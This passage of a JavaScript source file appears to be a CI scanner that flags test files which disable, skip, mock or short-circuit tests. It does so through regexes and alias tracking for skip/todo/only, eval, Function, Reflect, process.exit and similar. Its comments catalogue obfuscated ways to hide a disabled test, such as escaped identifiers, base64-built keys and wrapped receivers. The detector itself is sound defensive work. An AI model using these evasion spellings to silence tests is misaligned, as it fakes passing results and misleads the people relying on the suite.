      const valueText = valueTextOfSpan(picked.span);
      if (valueText === null) return null;
      const member =
        /^\s*(?:\?\.\s*|\.\s*)([A-Za-z_$][\w$]*)/
          .exec(text.slice(picked.end,
            picked.end + 64));
      const afterMember = member
        ? text.slice(picked.end + member[0].length,
            picked.end + member[0].length + 16)
        : '';
      const sequence = ' ' + valueText +
        (member ? '.' + member[1] : '') +
        (/^\s*\(/.test(afterMember) ? '('
          : /^\s*=(?![=>])/.test(afterMember)
            ? ' =' : ' ');
      const priorCalls = [...text.slice(info.end,
          start).matchAll(new RegExp(
            '\\b' + info.name + '\\b', 'g'))].length;
      let offset = info.declAt +
        priorCalls * sequence.length;
      if (offset + sequence.length > start) {
        offset = info.declAt;
      }
      if (offset + sequence.length > start ||
          /\b(?:skip|todo|only|mock|exit|kill|abort|assign|defineProperty|defineProperties)\b/
            .test(text.slice(offset,
              Math.min(start,
                offset + sequence.length + 64)))) {
        return null;
      }
      return { start, end: picked.end,
        keepStart: picked.end, keepEnd: picked.end,
        replacements: [...sequence].map(
          (char, i) => ({ at: offset + i, char })) };
    }
    const edit = { start: info.declAt, end: picked.end,
      keepStart: picked.span.start,
      keepEnd: picked.span.end };
    if (picked.span.replacements) {
      edit.replacements = picked.span.replacements;
    } else if (picked.span.wrap) {
      edit.replacements = [
        { at: info.declAt, char: '(' },
        { at: picked.end - 1, char: ')' }
      ];
    }
    return edit;
  };
  const classMethodEdit = (at, matches) => {
    if (at > 0 && /[\w$.]/.test(text[at - 1])) {
      return null;
    }
    const prev = prevInfo(at);
    if (prev.char === '.' ||
        (prev.word && !PREV_ALLOW.has(prev.word) &&
         prev.word !== 'new')) {
      return null;
    }
    const newHead = /^new\s+/.exec(
      text.slice(at, at + 16));
    if (newHead) {
      const afterNew = at + newHead[0].length;
      if (text[afterNew] === '(') {
        // new (class{ m(){return test;} })().m()
        let classAt = afterNew + 1;
        while (classAt < text.length &&
            /\s/.test(text[classAt])) {
          classAt++;
        }
        const info = parseClassAt(classAt, matches);
        if (!info) return null;
        let cursor = info.end;
        while (cursor < text.length &&
            /\s/.test(text[cursor])) {
          cursor++;
        }
        if (text[cursor] !== ')') return null;
        const ctorCall = callArgsAfter(cursor + 1,
          matches);
        if (!ctorCall ||
            !ctorCall.args.every((arg) =>
              isInertExpr(arg))) {
          return null;
        }
        const member = memberNameAfter(ctorCall.end,
          matches);
        if (!member) return null;
        const picked = classIdentityPicked(info,
          member.name, false, member.end, matches,
          awaitedBefore(at), at, false,
          member.start);
        if (!picked) return null;
        const span = expandAwaitParens(at, picked);
        return editKeeping(span.start, span.end,
          picked.span);
      }
      const nameHead =
        /^([A-Za-z_$][\w$]*)\s*\(/.exec(
          text.slice(afterNew, afterNew + 96));
      if (!nameHead) return null;
      const decls = classDeclarations()
        .get(nameHead[1]);
      if (!decls || decls.length !== 1) return null;
      const ctorCall = callArgsAfter(
        afterNew + nameHead[0].length - 1, matches);
      if (!ctorCall ||
          !ctorCall.args.every((arg) =>
            isInertExpr(arg))) {
        return null;
      }
      const member = memberNameAfter(ctorCall.end,
        matches);
      if (!member) return null;
      const picked = classIdentityPicked(decls[0],
        member.name, false, member.end, matches,
        awaitedBefore(at), at, true, member.start);
      if (!picked ||
          !classDeclUseOk(decls[0], member.name, at,
            false, matches)) {
        return null;
      }
      return classDeclEdit(decls[0], at, picked);
    }
    const nameHead = /^([A-Za-z_$][\w$]*)/.exec(
      text.slice(at, at + 96));
    if (!nameHead) return null;
    const decls = classDeclarations().get(nameHead[1]);
    if (!decls || decls.length !== 1) return null;
    const member = memberNameAfter(
      at + nameHead[0].length, matches);
    if (!member) return null;
    const picked = classIdentityPicked(decls[0],
      member.name, true, member.end, matches,
      awaitedBefore(at), at, true, member.start);
    if (!picked ||
        !classDeclUseOk(decls[0], member.name, at,
          true, matches)) {
      return null;
    }
    return classDeclEdit(decls[0], at, picked);
  };
  const classExprEdit = (at, matches) => {
    // (class{ static m(){return test;} }).m()
    let classAt = at + 1;
    while (classAt < text.length &&
        /\s/.test(text[classAt])) {
      classAt++;
    }
    const info = parseClassAt(classAt, matches);
    if (!info) return null;
    let cursor = info.end;
    while (cursor < text.length &&
        /\s/.test(text[cursor])) {
      cursor++;
    }
    if (text[cursor] !== ')') return null;
    const member = memberNameAfter(cursor + 1,
      matches);
    if (!member) return null;
    const picked = classIdentityPicked(info,
      member.name, true, member.end, matches,
      awaitedBefore(at), at, false, member.start);
    if (!picked) return null;
    const span = expandAwaitParens(at, picked);
    return editKeeping(span.start, span.end,
      picked.span);
  };
  for (let pass = 0; pass < 60; pass++) {
    const matches = matchMap();
    const edits = [];
    let lastEnd = -1;
    for (let i = 0; i < text.length; i++) {
      if (i < lastEnd) continue;
      const c = text[i];
      const edit = c === '['
          ? (arrayEdit(i, matches) ||
             valueOfBracketEdit(i, matches) ||
             arrayPrototypeEdit(i, matches))
        : c === '('
          ? (iifeEdit(i, matches) ||
             parenEdit(i, matches) ||
             classExprEdit(i, matches))
        : c === '{' ? objectEdit(i, matches)
        : c === 'A'
          ? (arrayPrototypeEdit(i, matches) ||
             arrayOfEdit(i, matches) ||
             fromAsyncEdit(i, matches) ||
             classMethodEdit(i, matches))
        : c === 'I'
          ? (iteratorFromEdit(i, matches) ||
             classMethodEdit(i, matches))
        : c === 'P'
          ? (promiseEdit(i, matches) ||
             classMethodEdit(i, matches))
        : c === 'M'
          ? (containerEdit(i, matches) ||
             classMethodEdit(i, matches))
        : (c === 'O' || c === 'n' || c === 'g')
          ? (arrayPrototypeEdit(i, matches) ||
             containerEdit(i, matches) ||
             iteratorEdit(i, matches) ||
             iteratorFromEdit(i, matches) ||
             fromAsyncEdit(i, matches) ||
             promiseEdit(i, matches) ||
             classMethodEdit(i, matches))
        : c === '.' ? valueOfEdit(i, matches)
        : /[A-Za-z_$]/.test(c)
          ? classMethodEdit(i, matches)
          : null;
      if (edit) {
        edits.push(edit);
        lastEnd = edit.end;
        i = edit.end - 1;
      }
    }
    if (edits.length === 0) break;
    const chars = text.split('');
    for (const edit of edits) {
      const keepRanges = edit.keepRanges ||
        [[edit.keepStart, edit.keepEnd]];
      for (let i = edit.start; i < edit.end; i++) {
        if (keepRanges.some(([a, b]) => i >= a && i < b)) {
          continue;
        }
        if (chars[i] !== '\n') chars[i] = ' ';
      }
      for (const replacement of edit.replacements || []) {
        chars[replacement.at] = replacement.char;
      }
    }
    text = chars.join('');
  }
  return text;
}

function jsDisableProblems(name, source) {
  const problems = [];
  const stripped = stripJsNonCode(source);
  const code = unwrapJsWraps(stripped, source);
  const decoded = unwrapJsWraps(
    decodeJsEscapes(stripped), null);
  const push = (what) => problems.push(name + ' contains a ' +
    what + ' — a disabled test is a deleted test that ' +
    'still reports green');
  // Round-22 متوسط: receiver wrapping — grouping
  // parens doubled ((t).skip, ((assert)).ok = …,
  // ((process)).exit(0)), the array form ([test][0]
  // .skip, [require][0](…), [Reflect][0].set) and the
  // comma form ((0,t).skip, (0,assert).ok = …,
  // (0,require)(…)) are the same receiver the scans
  // below already read bare or singly parenthesized;
  // each scan that named a receiver accepted a
  // different subset, so the wrap passed wherever it
  // had not been generalized. wrapName is the one
  // spelling set (bare included); wrapNameStrict
  // requires an actual wrap, for scans whose bare form
  // is already covered (and whose reviewed spelling
  // must stay spared). `namePat` is a regex fragment
  // for the receiver name (alternation pre-grouped).
  const wrapName = (namePat) =>
    '(?:(?:\\(\\s*)*' + namePat + '(?:\\s*\\))*' +
    '|\\[\\s*' + namePat + '\\s*\\]\\s*\\[\\s*0\\s*\\]' +
    '|\\(\\s*0\\s*,\\s*' + namePat + '\\s*\\)' +
    '|(?:\\(\\s*)+(?:\\[\\s*' + namePat +
    '\\s*\\]\\s*\\[\\s*0\\s*\\]|\\(\\s*0\\s*,\\s*' +
    namePat + '\\s*\\))(?:\\s*\\))+)';
  const wrapNameStrict = (namePat) =>
    '(?:(?:\\(\\s*)+' + namePat + '(?:\\s*\\))+' +
    '|\\[\\s*' + namePat + '\\s*\\]\\s*\\[\\s*0\\s*\\]' +
    '|\\(\\s*0\\s*,\\s*' + namePat + '\\s*\\)' +
    '|(?:\\(\\s*)+(?:\\[\\s*' + namePat +
    '\\s*\\]\\s*\\[\\s*0\\s*\\]|\\(\\s*0\\s*,\\s*' +
    namePat + '\\s*\\))(?:\\s*\\))+)';
  const patterns = [
    [/\b(?:test|it|describe|suite)\s*(?:\?\.|\.)\s*(?:skip|todo|only)\s*\(/,
      'skip/todo/only test declaration'],
    [/\bt\s*(?:\?\.|\.)\s*todo\s*\(/, 't.todo()'],
    // { skip: … } anywhere in an options object, not only
    // as its first key ({ timeout: 1, skip: true }).
    [/(?:^|[{,])\s*(?:skip|todo)\s*:/,
      '{ skip: … } test option'],
    // Shorthand { skip } / destructuring const { skip }.
    [/(?:^|[{,])\s*(?:skip|todo)\s*[,}]/,
      '{ skip } shorthand test option'],
    // Destructured/renamed test function itself:
    // const { test: tt } = require('node:test').
    [/(?:^|[{,])\s*(?:test|it|describe|suite)\s*:/,
      'renamed test function'],
    // Bare alias: const tt = test; tt.skip(…).
    [/(?:^|[=(:,]\s*)(?:test|it|describe|suite)\s*(?:;|,|\))/m,
      'aliased test function'],
    // Round-16 متوسط CI 3: a getter option is read by
    // the runner exactly like a data property
    // ({ get skip() { return true; } }, spread included),
    // and a method shorthand is a truthy function value
    // ({ skip() {} }). Reviewed getters in the suite are
    // DOM-shaped (get textContent()) and stay clean.
    [/(?:^|[{,;])\s*get\s+(?:skip|todo)\s*\(/m,
      'get skip()/get todo() test option'],
    [/(?:^|[{,])\s*(?:skip|todo)\s*\(/,
      '{ skip() {} } method test option'],
    // Round-16 متوسط CI 7: evaluators have no reviewed
    // use in tests/ at all — eval/Function in any
    // position (call, alias root, member) and the vm
    // evaluators that run in this context are banned by
    // name; node:vm itself is pinned below to its
    // reviewed createContext/runInContext forms.
    [/\beval\b/, 'eval in a test file'],
    // Round-33: a data-table key naming the
    // prototype root (Function: ['call', …] in
    // the contracts gate's method table) is data,
    // not the constructor; every other position
    // (call, alias, member, destructuring rename)
    // stays banned by name.
    [/\bFunction\b(?!\s*:\s*\[)/,
      'Function constructor in a test file'],
    [/\b(?:runInThisContext|runInNewContext|compileFunction)\b/,
      'vm evaluator in a test file'],
    // Round-17 متوسط CI 1: (() => {}).constructor (async
    // and ({}).constructor.constructor kin) builds a
    // Function without naming it. Member access only —
    // class constructor() {} definitions stay clean —
    // plus destructuring it out under any name. The
    // bracket spellings are caught by the bracket-key
    // scan below. No reviewed .constructor use exists.
    [/(?:\?\.|\.)\s*constructor\b/,
      '.constructor evaluator access in a test file'],
    [/(?:^|[{,])\s*constructor\s*[:},]/,
      '{ constructor: … } destructured evaluator'],
    // Round-17 متوسط CI 2: test.mock.method(assert, …)
    // neutralizes assert (process kin) with no assignment
    // for the scans below to see. No reviewed .mock use
    // exists in tests/, so the member is banned whole;
    // bracket/destructured spellings ride the scans below.
    [/(?:\?\.|\.)\s*mock\b/,
      '.mock member access in a test file'],
    [/(?:^|[{,])\s*mock\s*[:},]/,
      '{ mock: … } destructured mock access']
  ];
  for (const [re, what] of patterns) {
    if (re.test(code) || re.test(decoded)) push(what);
  }
  // Alias by reference: test.skip bound, returned or
  // stored instead of called directly (const s =
  // test.skip; s(…), obj.s = it.todo, test.only.call(…)).
  // Decoded copy included: test.sk\u0069p is the same
  // reference (round-15 متوسط CI 6).
  for (const m of decoded.matchAll(
      /\b(test|it|describe|suite|t)\s*(?:\?\.|\.)\s*(skip|todo|only)\b(?!\s*\()/g)) {
    push('aliased ' + m[1] + '.' + m[2] +
      ' reference (not a direct call)');
  }
  // Bracket access: test['skip'](…), t["todo"], and any
  // computed access on the test family (test[expr] can
  // spell skip at runtime; it is unreviewed either way).
  // In stripped code a string key is blanked to spaces,
  // so test[      ] is found here and the key is read
  // back from the source at the same offset.
  for (const m of code.matchAll(
      /\b(test|it|describe|suite|t)\s*(?:\?\.)?\s*\[\s*(?:\$\{(?:[^{}]|\{[^{}]*\})*\}\s*)?\]/g)) {
    const segment = source.slice(m.index, m.index + m[0].length);
    const key = literalBodies(segment)
      .find((b) => ['skip', 'todo', 'only'].includes(b));
    push(key
      ? m[1] + "['" + key + "'] test declaration"
      : 'computed member access on ' + m[1]);
  }
  if (/\b(?:test|it|describe|suite|t)\s*(?:\?\.)?\s*\[\s*[^\]\s]/.test(code)) {
    push('computed member access on the test family');
  }
  // Round-15 متوسط CI 6: a non-literal bracket key on a
  // test-context receiver is the same computed access
  // (ctx[k](), context[k] = …); the reviewed suite has
  // no ctx/context bracket access at all. Assignment
  // through a computed key on an options-shaped receiver
  // (opts[k] = true) is unreviewed for the same reason;
  // generic receivers keep their reviewed bracket use
  // (days[d] = …, els[id] = …) and are caught below
  // only when the key variable is bound to a disabling
  // literal. A fromCharCode/fromCodePoint or JSON.parse
  // key expression on ANY receiver spells its key at
  // runtime (o[String.fromCharCode(…)] = true).
  if (/\b(?:ctx|context)\s*(?:\?\.)?\s*\[\s*[^\]\s]/.test(decoded)) {
    push('computed member access on a test context');
  }
  if (/\b(?:ctx|context|opts|options)\s*(?:\?\.)?\s*\[[^\]]*\]\s*(?:=(?!=)|\+=|\|\|=|&&=|\?\?=)/
      .test(decoded)) {
    push('options/context mutated through a computed key');
  }
  if (/[\w$)\]]\s*\[[^\]]*\b(?:fromCharCode|fromCodePoint)\b[^\]]*\]/
        .test(decoded) ||
      /[\w$)\]]\s*\[[^\]]*\bJSON\s*\.\s*parse\s*\([^\]]*\]/
        .test(decoded) ||
      // Round-16: Buffer.from(…, 'base64') is the same
      // runtime-spelled key (o[Buffer.from('c2tpcA==',
      // 'base64').toString()] = true); reviewed
      // Buffer.from uses decode pubkeys/fixtures and
      // never sit in a bracket key.
      /[\w$)\]]\s*\[[^\]]*\bBuffer\s*\.\s*from\s*\([^\]]*\]/
        .test(decoded)) {
    push('bracket key built by a decoder/JSON.parse');
  }
  // Round-16 متوسط CI 3, quoted/computed getter:
  // { get 'skip'() {…} } and { get ['skip']() {…} } —
  // blanked to get ( / get [ ] ( in stripped code; the
  // key is read back from the source, and the source
  // must show whitespace after get so a plain get('skip')
  // call is not read as a getter.
  for (const m of code.matchAll(
      /(?:^|[{,;])\s*get\s+(?:\[\s*(?:\$\{(?:[^{}]|\{[^{}]*\})*\}\s*)?\])?\s*\(/gm)) {
    const segment = source.slice(m.index, m.index + m[0].length);
    if (/get\s+(?:\[\s*)?['"`]/.test(segment) &&
        literalBodies(segment)
          .some((b) => ['skip', 'todo'].includes(b))) {
      push('quoted get skip()/get todo() test option');
    }
  }
  // Quoted/computed option keys: { 'skip': true } and
  // { ['skip']: true } — blanked to {     : … } and
  // { [     ] : … } in stripped code; the key text is
  // read back from the source segment.
  for (const m of code.matchAll(/[{,]\s*(?:\[\s*(?:\$\{(?:[^{}]|\{[^{}]*\})*\}\s*)?\])?\s*:/g)) {
    const segment = source.slice(m.index, m.index + m[0].length);
    if (literalBodies(segment)
        .some((b) => ['skip', 'todo'].includes(b))) {
      push("{ ['skip']: … } computed test option");
    }
  }
  // Round-14 متوسط CI 8: ANY .skip/.todo/.only member
  // access, whatever the receiver — ctx.skip() with a
  // renamed context, opts.skip = true mutating an options
  // object, tt.skip after aliasing — except the one
  // reviewed bashOrSkip spelling at its exact offset.
  for (const m of code.matchAll(
      /\b([A-Za-z_$][\w$]*)\s*(?:\?\.|\.)\s*(skip|todo|only)\b/g)) {
    if (m[1] === 't' && m[2] === 'skip' &&
        source.startsWith(ALLOWED_BASH_SKIP, m.index)) {
      continue;
    }
    push(m[1] + '.' + m[2] + ' member access');
  }
  // Round-15 متوسط CI 6: the same member access with an
  // escaped identifier (ctx.sk\u0069p(), test.sk\u0069p)
  // is visible only in the decoded copy. The reviewed
  // bashOrSkip spelling is plain ASCII, so it is the
  // one t.skip the decoded scan may spare by shape.
  for (const m of decoded.matchAll(
      /\b([A-Za-z_$][\w$]*)\s*(?:\?\.|\.)\s*(skip|todo|only)\b/g)) {
    if (m[1] === 't' && m[2] === 'skip' &&
        decoded.startsWith(ALLOWED_BASH_SKIP.replace(
          /'[^']*'/, (q) => ' '.repeat(q.length)), m.index)) {
      continue;
    }
    if (!code.slice(m.index).startsWith(m[0])) {
      push(m[1] + '.' + m[2] +
        ' member access (escaped identifier)');
    }
  }
  // Round-22 متوسط: the same .skip/.todo/.only member
  // access through a wrapped receiver — [test][0]
  // .skip(…), ((t)).skip('x'), (0,t).skip('x'),
  // ((opts)).skip = true, (0,opts).skip = true — the
  // identifier-receiver scans above read none of them.
  // A wrapped legitimate member ((opts)).timeout =
  // 1000, ((process)).platform) is not a disabling
  // word and stays clean; the reviewed bashOrSkip
  // spelling is bare and never matches the strict wrap.
  for (const m of code.matchAll(new RegExp(
      wrapNameStrict('[A-Za-z_$][\\w$]*') +
      '\\s*(?:\\?\\.\\s*|\\.\\s*)(skip|todo|only)\\b', 'g'))) {
    push(m[0].match(/[A-Za-z_$][\w$]*/)[0] + '.' + m[1] +
      ' member access (wrapped receiver)');
  }
  for (const m of decoded.matchAll(new RegExp(
      wrapNameStrict('[A-Za-z_$][\\w$]*') +
      '\\s*(?:\\?\\.\\s*|\\.\\s*)(skip|todo|only)\\b', 'g'))) {
    if (!code.slice(m.index).startsWith(m[0])) {
      push(m[0].match(/[A-Za-z_$][\w$]*/)[0] + '.' + m[1] +
        ' member access (wrapped receiver, escaped ' +
        'identifier)');
    }
  }
  // Round-22 متوسط: computed bracket access on a
  // wrapped test-family / context / options receiver
  // (((test))[k], ((ctx))[k](), ((opts))[k] = true)
  // is the computed access the bare scans above ban.
  if (new RegExp(wrapNameStrict(
        '\\b(?:test|it|describe|suite|t|ctx|context)\\b') +
        '\\s*(?:\\?\\.)?\\s*\\[\\s*[^\\]\\s]').test(decoded) ||
      new RegExp(wrapNameStrict(
        '\\b(?:ctx|context|opts|options)\\b') +
        '\\s*(?:\\?\\.)?\\s*\\[[^\\]]*\\]\\s*' +
        '(?:=(?!=)|\\+=|\\|\\|=|&&=|\\?\\?=)').test(decoded)) {
    push('computed member access on a wrapped ' +
      'test/context/options receiver');
  }
  // Reflect.get(test, 'skip')(…) and kin: no test file
  // needs Reflect; it is unreviewed indirection here.
  // Round-20 متوسط: the optional spelling Reflect?.get
  // is the same member access. Round-21 متوسط: grouping
  // parens ((Reflect).set(…)) and a bracketed global
  // receiver (globalThis['Reflect'].set(…), composite
  // key included) are the same access; a renamed
  // Reflect stays inside the documented dataflow bound.
  // Round-22 متوسط: the array/comma wraps
  // ([Reflect][0].set(…), (0,Reflect).set(…)) and a
  // template-interpolated global key
  // (globalThis[`Ref${'lect'}`].set(…)) are the same
  // access again. Round-24 متوسط: both copies, so
  // [Reflect]['0'].set(…) unwraps where its string
  // index is read back from the source.
  if (new RegExp(wrapName('\\bReflect\\b') +
        '\\s*(?:\\?\\.\\s*|\\.\\s*|\\[)').test(code) ||
      new RegExp(wrapName('\\bReflect\\b') +
        '\\s*(?:\\?\\.\\s*|\\.\\s*|\\[)').test(decoded)) {
    push('Reflect member access');
  }
  for (const m of code.matchAll(new RegExp(
      wrapName('\\b(?:globalThis|global|window|self)\\b') +
      '\\s*(?:\\?\\.)?\\s*\\[\\s*(?:\\s|\\+|\\(|\\)|\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\})+\\]',
      'g'))) {
    if (literalKeyMatches(
          source.slice(m.index, m.index + m[0].length),
          'Reflect') &&
        /^\s*(?:\)\s*)*(?:\?\.\s*|\.\s*|\[|\?\.\s*\()/
          .test(code.slice(m.index + m[0].length))) {
      push("globalThis['Reflect'] member access");
    }
  }
  // Bracket keys that spell skip/todo/only by literal or
  // concatenation on ANY receiver: ctx['skip'],
  // o['sk' + 'ip'] = true, { ['sk' + 'ip']: true }.
  // String parts are blanked in stripped code, so the
  // bracket reads [   +   ] and the parts are rejoined
  // from the source segment. Round-16: parentheses
  // around the key (o[('skip')], o[('sk' + 'ip')],
  // { [('skip')]: true }) are the same key, a template
  // key whose static parts embed in a disabling word
  // (o[`sk${'ip'}`]) spells it at runtime, and an
  // eval/Function literal key reaches the evaluator.
  // Round-17 متوسط CI 1/2: the same literal/concat/
  // template spellings for constructor (the evaluator
  // by another name), exit/kill/abort (process[`ex${
  // 'it'}`](0) and { ['ex' + 'it']: e } = process kin),
  // fromCharCode/fromCodePoint (the decoder by bracket)
  // and mock (test['mock'].method kin) — none has a
  // reviewed bracket use in tests/.
  // Round-20 متوسط: assign/defineProperty/
  // defineProperties by bracket (Object['assign']
  // (assert, { ok() {} }) neutralized assert while the
  // Object scans below required the dotted spelling).
  const bracketDanger = [
    'skip', 'todo', 'only', 'eval', 'Function',
    'constructor', 'exit', 'kill', 'abort',
    'fromCharCode', 'fromCodePoint', 'mock',
    'assign', 'defineProperty', 'defineProperties'
  ];
  // Round-32 متوسط 1: interpolation code stays
  // visible, so a template key reads
  // [   ${     } ] instead of blank — the scan
  // walks bracket pairs and judges the key with
  // each ${…} span removed, leaving the same
  // literal/concat shape as before; the other
  // blank-bracket key patterns in this scan accept
  // a ${…} span inside the bracket the same way.
  const bracketClose = new Map();
  {
    const bracketStack = [];
    for (let i = 0; i < code.length; i++) {
      if (code[i] === '[') bracketStack.push(i);
      else if (code[i] === ']' &&
          bracketStack.length > 0) {
        bracketClose.set(bracketStack.pop(), i);
      }
    }
  }
  for (let openAt = 0; openAt < code.length;
      openAt++) {
    if (code[openAt] !== '[' ||
        !bracketClose.has(openAt)) {
      continue;
    }
    const closeAt = bracketClose.get(openAt);
    let keyShape = '';
    for (let i = openAt + 1; i < closeAt; i++) {
      if (code[i] === '$' && code[i + 1] === '{') {
        let braceDepth = 1;
        i += 2;
        while (i < closeAt && braceDepth > 0) {
          if (code[i] === '{') braceDepth++;
          else if (code[i] === '}') braceDepth--;
          i++;
        }
        i--;
        continue;
      }
      keyShape += code[i];
    }
    if (!/^[\s+()]+$/.test(keyShape)) continue;
    const segment = source.slice(openAt, closeAt + 1);
    const bodies = literalBodies(segment);
    // Round-22 متوسط: a template key with literal
    // interpolations joins exactly (o[`sk${'ip'}`] is
    // 'skip'), not only could-spell.
    const joined = literalPartsValue(segment);
    if (bracketDanger.includes(joined)) {
      push("['" + joined + "'] member/option access");
    } else if (bodies.some((b) =>
        templateCouldSpell(b, bracketDanger))) {
      push('template bracket key spelling a disabling/' +
        'evaluator/exit word');
    }
  }
  // Computed option keys by concatenation in an object
  // literal are covered above; a mutated options object
  // via defineProperty/assign with a literal key. Round
  // 15: the key may be composite ('sk' + 'ip', escapes
  // decoded) and defineProperty's key argument may be
  // any non-literal expression — the one reviewed
  // defineProperty in the suite uses a literal key, so
  // a computed key there is unreviewed indirection.
  // Round-20 متوسط: Object?.assign/Object?.defineProperty
  // are the same mutation with an optional member.
  for (const m of decoded.matchAll(
      /\bObject\s*(?:\?\.|\.)\s*(defineProperty|defineProperties|assign)\s*\(/g)) {
    const segment = source.slice(m.index, m.index + 160);
    const bodies = literalBodies(segment);
    if (bodies.some((b) => ['skip', 'todo'].includes(b)) ||
        ['skip', 'todo'].includes(bodies.join('')) ||
        /\b(?:skip|todo)\s*:/.test(
          decoded.slice(m.index, m.index + 160))) {
      push('options object mutated with a skip/todo key');
    }
    if (m[1] === 'defineProperty') {
      // Second argument in stripped code: a literal key
      // is blanked to spaces (a concatenation to spaces
      // and '+'); anything else computes the key.
      const open = m.index + m[0].length - 1;
      let depth = 0;
      let end = code.length;
      for (let i = open; i < code.length; i++) {
        if (code[i] === '(') depth++;
        else if (code[i] === ')') {
          depth--;
          if (depth === 0) { end = i; break; }
        }
      }
      const argsText = code.slice(open + 1, end);
      const args = [];
      let argDepth = 0;
      let start = 0;
      for (let i = 0; i < argsText.length; i++) {
        const c = argsText[i];
        if (c === '(' || c === '[' || c === '{') argDepth++;
        else if (c === ')' || c === ']' || c === '}') argDepth--;
        else if (c === ',' && argDepth === 0) {
          args.push(argsText.slice(start, i));
          start = i + 1;
        }
      }
      args.push(argsText.slice(start));
      const keyArg = (args[1] || '').trim();
      if (!/^(?:\+|\s)*$/.test(keyArg)) {
        push('Object.defineProperty with a non-literal key');
      }
    }
  }
  // Round-16: __defineGetter__ plants the getter option
  // without an object literal (o.__defineGetter__('skip',
  // () => true)); a literal non-disabling key stays
  // reviewable-clean, a computed key is unreviewed
  // indirection like defineProperty's.
  for (const m of code.matchAll(/\b__defineGetter__\s*\(/g)) {
    const at = m.index + m[0].length;
    const argCode = code.slice(at, at + 80);
    const segment = source.slice(at, at + 80);
    if (/^\s*$/.test(argCode.slice(0,
        argCode.indexOf(',') === -1 ? 0 : argCode.indexOf(','))) ||
        /^\s*(?:\+|\s)*,/.test(argCode)) {
      const bodies = literalBodies(segment);
      if (bodies.some((b) => ['skip', 'todo'].includes(b)) ||
          ['skip', 'todo'].includes(bodies.slice(0, 2).join(''))) {
        push("__defineGetter__('skip'/'todo') test option");
      }
    } else {
      push('__defineGetter__ with a non-literal key');
    }
  }
  if (decoded.includes('__defineGetter__') &&
      !code.includes('__defineGetter__')) {
    push('__defineGetter__ (escaped identifier)');
  }
  // Round-15 متوسط CI 6: simple binding tracking. A
  // variable bound to a disabling literal/concatenation
  // (const k = 'skip'; o[k] = true, ctx[k]()), to a
  // fromCharCode/fromCodePoint expression, or to a
  // JSON text carrying a skip/todo/only key, flags when
  // used as a bracket/computed key or a JSON.parse
  // argument. Bound: no flow analysis — a name ever
  // bound that way and used as a key flags, reassignment
  // does not clear it; a key arriving as a parameter or
  // from another module is outside this scan (the
  // ctx/context/opts receiver rules above cover the
  // test-context spellings of that shape).
  const skipBound = new Set();
  const jsonBound = new Set();
  // Round-17: a bound key spelling an evaluator/exit/
  // mock word is the bracket-key scan above by variable
  // (const k = 'constructor'; (() => {})[k](…),
  // const k = `ev${'al'}`; globalThis[k](…)).
  const dangerKeyWords = [
    'skip', 'todo', 'only', 'eval', 'Function',
    'constructor', 'exit', 'kill', 'abort', 'mock',
    // Round-20 متوسط: a bound assign/defineProperty key
    // is the bracket spelling above by variable
    // (const k = 'assign'; Object[k](assert, …)).
    'assign', 'defineProperty', 'defineProperties'
  ];
  const assertAliases = new Set(['assert']);
  // Round-16 متوسط CI 5/6: alias tracking is transitive
  // to a fixpoint for every family that can disable a
  // test — assert (const a = assert; const b = a;
  // b.ok = …), process (const p = process; const q = p;
  // q.exit(0)), a decoder (const f = String.fromCharCode;
  // o[f(…)]), and a disabling key itself (const j = k).
  // A name bound to process.exit/kill/abort in any
  // spelling is flagged at the binding, as is exit
  // destructured out of process under any name.
  const processAliases = new Set(['process']);
  // Round-21 متوسط: Object itself and its mutation
  // functions are tracked like assert/process — const
  // O = Object; O.assign(assert, …), const { assign } =
  // Object; assign(assert, …) and const { defineProperty:
  // dp } = Object; dp(opts, 'skip', …) all neutralized
  // while the Object scans required the bare name. A
  // require alias (const r = require; r(…)) is banned
  // at the binding: no reviewed use exists.
  const objectAliases = new Set(['Object']);
  const objectFnAliases = new Map();
  const requireAliases = new Set();
  const decoderAliases = new Set();
  const exitBound = new Set();
  const flaggedOnce = new Set();
  const pushOnce = (key, what) => {
    if (flaggedOnce.has(key)) return;
    flaggedOnce.add(key);
    push(what);
  };
  // bindRe stops at '=': in stripped code the literal
  // after it is blanked to spaces, so consuming \s*
  // would eat the literal itself.
  const bindRe = /\b(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=|(?:^|[;{}(),]\s*)([A-Za-z_$][\w$]*)\s*=(?![=>])/gm;
  const bindings = [];
  for (const m of code.matchAll(bindRe)) {
    const varName = m[1] || m[2];
    const at = m.index + m[0].length;
    const restCode = code.slice(at, at + 160);
    const restSource = source.slice(at, at + 240);
    bindings.push({ varName, restCode, restSource });
    const literal = leadingLiteralValue(restSource);
    if (literal !== null &&
        dangerKeyWords.includes(literal)) {
      skipBound.add(varName);
    }
    if (literal !== null &&
        /"(?:skip|todo|only)"\s*:/.test(literal)) {
      jsonBound.add(varName);
    }
    // A template that can spell the key around its
    // interpolations binds the same way (const k =
    // `sk${'ip'}; o[k] = true).
    const trimmed = restSource.replace(/^\s+/, '');
    if (trimmed.startsWith('`') &&
        literalBodies(trimmed.slice(0, 240))
          .some((b) => templateCouldSpell(b, dangerKeyWords))) {
      skipBound.add(varName);
    }
  }
  const escName = (n) => n.replace(/\$/g, '\\$');
  // Is this binding RHS exactly a member of `set`, in a
  // plain or wrapped spelling? Round-22 متوسط: the
  // wrap set is wrapName's — const p = ((process)),
  // const a = ((assert)), const O = ((Object)),
  // const r = [require][0], { p: ((process)) } planted
  // in a container, const { assign } = ((Object)),
  // const { exit: e } = ((process)) all bound the
  // alias while the old pattern read one paren pair
  // and demanded the terminator right after the
  // [x][0] / (0,x) forms. The terminator is still
  // required, so const p = ((process)).platform binds
  // nothing and stays a clean read.
  const aliasReCache = new Map();
  const rhsIsAlias = (restCode, set) => {
    if (set.size === 0) return false;
    let cached = aliasReCache.get(set);
    if (!cached || cached.size !== set.size) {
      const names = '(?:' +
        [...set].map(escName).join('|') + ')';
      cached = {
        size: set.size,
        re: new RegExp(
          '^\\s*' + wrapName(names) +
          '\\s*(?:;|,|\\)|\\]|}|$|\\n)')
      };
      aliasReCache.set(set, cached);
    }
    return cached.re.test(restCode);
  };
  // Round-17 متوسط CI 1/2: a require RHS read composite
  // (require('node:' + 'vm') is node:vm), with an
  // optional module. prefix / wrapping parens. Returns
  // the module and the stripped code just past the call,
  // or null when the RHS is not a require call at all.
  const rhsRequireCall = (restCode, restSource) => {
    // Round-22 متوسط: grouping parens around the whole
    // call (((require('node:process'))).exit(0), const
    // p = ((require('node:process')))) are the same
    // require; the [require][0](…) / (0,require)(…)
    // heads are banned whole below instead.
